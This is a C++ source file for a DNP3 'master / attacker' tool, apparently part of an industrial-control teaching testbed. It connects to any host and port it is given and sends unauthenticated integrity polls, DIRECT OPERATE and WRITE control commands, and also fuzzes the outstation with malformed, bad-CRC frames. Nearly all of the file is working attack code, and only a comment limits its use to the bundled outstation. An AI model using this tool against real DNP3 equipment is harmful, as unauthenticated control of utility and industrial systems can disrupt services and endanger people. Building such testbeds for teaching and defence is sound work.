// dnp3_toolkit.cpp
//
// Minimal DNP3 master / attacker against dnp3_outstation. Demonstrates that,
// like Modbus TCP, base DNP3 has no authentication: any reachable master can
// read every point (integrity poll / enumeration) or issue control commands
// (OPERATE / WRITE) with no credential.
//
//   read                  integrity poll (read class 0) - enumeration
//   operate <index> <val> DIRECT OPERATE a point - unauthenticated control
//   write <index> <val>   WRITE a point
//   fuzz <n>              send malformed / bad-CRC / random-function frames
//
// Teaching/testbed client only; use against the bundled outstation.

#include "dnp3_wire.h"

#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cstdint>
#include <string>
#include <vector>
#include <unistd.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <sys/socket.h>

namespace {

bool send_full(int s, const uint8_t *b, size_t n) {
    size_t t = 0; while (t < n) { ssize_t r = send(s, b + t, n - t, 0); if (r <= 0) return false; t += (size_t)r; } return true;
}

int connect_to(const char *host, int port) {
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) return -1;
    struct sockaddr_in a{}; a.sin_family = AF_INET; a.sin_port = htons(port);
    inet_pton(AF_INET, host, &a.sin_addr);
    if (connect(s, (struct sockaddr *)&a, sizeof(a)) < 0) { close(s); return -1; }
    return s;
}

void read_response(int s) {
    uint8_t buf[512];
    ssize_t n = recv(s, buf, sizeof(buf), 0);
    if (n > 2 && buf[0] == dnp3::START1 && buf[1] == dnp3::START2)
        printf("[+] response: %zd-byte DNP3 frame (func 0x%02X)\n", n, (n >= 13 ? buf[12] : 0));
    else if (n > 0)
        printf("[+] response: %zd bytes\n", n);
    else
        printf("[-] no response\n");
}

void usage(const char *p) {
    fprintf(stderr,
        "Usage: %s <host> <port> <mode> [args]\n"
        "  read                   integrity poll (enumeration)\n"
        "  operate <index> <val>  DIRECT OPERATE a point (unauthenticated control)\n"
        "  write <index> <val>    WRITE a point\n"
        "  fuzz <n>               send malformed / bad-CRC / random frames\n", p);
}

} // namespace

int main(int argc, char **argv) {
    if (argc < 4) { usage(argv[0]); return 1; }
    const char *host = argv[1];
    int port = atoi(argv[2]);
    std::string mode = argv[3];

    int s = connect_to(host, port);
    if (s < 0) { fprintf(stderr, "[-] connect failed\n"); return 1; }

    const uint16_t OUT = 10, ME = 1;
    if (mode == "read") {
        auto f = dnp3::build_frame(OUT, ME, 0x44, dnp3::app_fragment(dnp3::FC_READ));
        printf("[*] integrity poll (read) -> no authentication required\n");
        send_full(s, f.data(), f.size()); read_response(s);
    } else if (mode == "operate" && argc >= 6) {
        std::vector<uint8_t> pl = dnp3::le16((uint16_t)atoi(argv[4]));
        auto v = dnp3::le16((uint16_t)atoi(argv[5])); pl.insert(pl.end(), v.begin(), v.end());
        auto f = dnp3::build_frame(OUT, ME, 0x44, dnp3::app_fragment(dnp3::FC_DIRECT_OPERATE, pl));
        printf("[*] DIRECT OPERATE index=%s value=%s -> unauthenticated control\n", argv[4], argv[5]);
        send_full(s, f.data(), f.size()); read_response(s);
    } else if (mode == "write" && argc >= 6) {
        std::vector<uint8_t> pl = dnp3::le16((uint16_t)atoi(argv[4]));
        auto v = dnp3::le16((uint16_t)atoi(argv[5])); pl.insert(pl.end(), v.begin(), v.end());
        auto f = dnp3::build_frame(OUT, ME, 0x44, dnp3::app_fragment(dnp3::FC_WRITE, pl));
        printf("[*] WRITE index=%s value=%s\n", argv[4], argv[5]);
        send_full(s, f.data(), f.size()); read_response(s);
    } else if (mode == "fuzz") {
        int n = (argc >= 5) ? atoi(argv[4]) : 50;
        printf("[*] sending %d malformed frames...\n", n);
        for (int i = 0; i < n; i++) {
            auto f = dnp3::build_frame((uint16_t)(rand() & 0xffff), ME,
                                       (uint8_t)(rand() & 0xff),
                                       dnp3::app_fragment((uint8_t)(rand() & 0xff),
                                                          dnp3::le16((uint16_t)(rand() & 0xffff))));
            if ((i & 1) && !f.empty()) f[f.size() - 1] ^= 0xff; // corrupt a CRC byte
            if (!send_full(s, f.data(), f.size())) break;
        }
        printf("[+] fuzz done\n");
    } else {
        usage(argv[0]); close(s); return 1;
    }
    close(s);
    return 0;
}
